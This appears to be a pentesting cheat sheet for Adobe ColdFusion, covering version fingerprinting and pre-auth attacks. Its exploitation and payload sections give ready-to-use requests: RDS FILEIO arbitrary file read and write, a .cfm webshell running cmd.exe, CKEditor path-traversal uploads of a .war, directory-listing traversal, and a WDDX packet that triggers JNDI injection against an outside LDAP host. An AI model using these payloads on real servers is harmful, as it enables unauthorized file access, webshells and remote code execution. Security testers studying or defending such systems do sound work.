# Adobe ColdFusion Pentesting (RDS FILEIO, CKEditor traversal, WDDX JNDI)

`network-services-pentesting/pentesting-web/adobe-coldfusion.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/adobe-coldfusion.md)

> Adobe ColdFusion (CFML/Java app server) exposes version fingerprinting plus pre-auth file-read/write-to-RCE, file-manager path traversal, and _cfclient WDDX bean-instantiation JNDI (APSB26-68 cluster).

## Fire when you see (fingerprints)
- .cfm/.cfc resources, /CFIDE/, /cf_scripts/ paths
- ColdFusion admin login images under /CFIDE/administrator/images/ (mx_login.gif, background.jpg, componentutilslogin.jpg)
- Default port 8500
- ColdFusion 2025 <= Update 9 / 2023 <= Update 20 (APSB26-68 affected; fixed U10/U21)


## Detection
- Fingerprint major version by MD5 of /CFIDE/administrator/images/mx_login.gif|background.jpg|componentutilslogin.jpg vs provided table (MX7..2021)
- nuclei adobe-coldfusion-detect template
- WDDX JNDI safe check: point dataSourceName at an OOB DNS name and watch for the lookup


## Exploitation
- RDS filesystem RPC (if RDS enabled + RDS auth disabled): POST /CFIDE/main/ide.cfm?ACTION=FILEIO with length-prefixed body (count:0000<len>:field...); FILEIO ops READ/WRITE/RENAME/REMOVE/EXISTENCE/CREATE/CF_DIRECTORY
- Arbitrary file read via READ op (e.g. C:\Windows\win.ini) returns length-prefixed file data as CF service identity
- Arbitrary write: WRITE a .cfm into a served doc root then GET it -> CFML execution (cfexecute cmd.exe) as CF service account
- CKEditor file manager (if uploads enabled, unauth): POST /cf_scripts/scripts/ajax/ckeditor/plugins/filemanager/upload.cfm multipart path=home/../../../ traversal to drop file in wwwroot
- _cfclient WDDX: CFC invoked with _cfclient=true parses argumentCollection as WDDX if not JSON; <struct type='Lclass;'> loads class with no-arg ctor + calls setters -> arbitrary bean property set


## Escalation
- WRITE primitive -> .cfm webshell -> RCE
- WDDX with com.sun.rowset.JdbcRowSetImpl: set dataSourceName=attacker URL then autoCommit=true -> JNDI lookup -> JNDI injection RCE (entry e.g. /CFIDE/adminapi/accessmanager.cfc?method=foo&_cfclient=true)
- getfmfiles directory-listing traversal enumerates install paths, backups, config dirs, upload targets


## Bypasses
- CKEditor path= parent-directory components escape file-manager root (patch added jspf/cfmail/war to prohibited extensions)
- RDS canonicalization patch rejects empty/NUL/.. but shows no allowed-root check - canonicalization alone != containment


## Payloads
```
RDS read: 2:000018:C:\Windows\win.ini00004:READ (POST /CFIDE/main/ide.cfm?ACTION=FILEIO)
RDS write: 4:...:<path>shell.cfm00005:WRITE...<cfexecute name="cmd.exe" arguments="/c whoami" variable="o"></cfexecute><cfoutput>#o#</cfoutput>
CKEditor: curl .../filemanager/upload.cfm -F 'path=home/../../../../../../../../ColdFusion2025/cfusion/wwwroot/' -F 'file=@poc.war'
getfmfiles: GET /cf_scripts/.../filemanager.cfc?method=getfmfiles&path=../../../../ColdFusion2025/
WDDX: argumentCollection=<wddxPacket version='1.0'><data><struct type='xcom.sun.rowset.JdbcRowSetImplx'><var name='dataSourceName'><string>ldap://oast.example/x</string></var><var name='autoCommit'><boolean value='true'/></var></struct></data></wddxPacket>
```


## Tools
- nuclei (adobe-coldfusion-detect, CVE-2023-29300 templates)
- curl


## Notes
- RDS attacks demonstrated require RDS enabled and (in test config) RDS security disabled - both off by default
- CKEditor upload/dir-nav disabled by default - requires admin to enable
- Fixes/bypasses are version-specific; do not assume behaviour across CF updates or other WDDX parsers
- WDDX <struct type> drops first+last char of type string (Lclass; signature trick)


## Related
- Server-side path traversal / file inclusion
- Unsafe file upload
- JNDI injection
- CVE-2023-29300
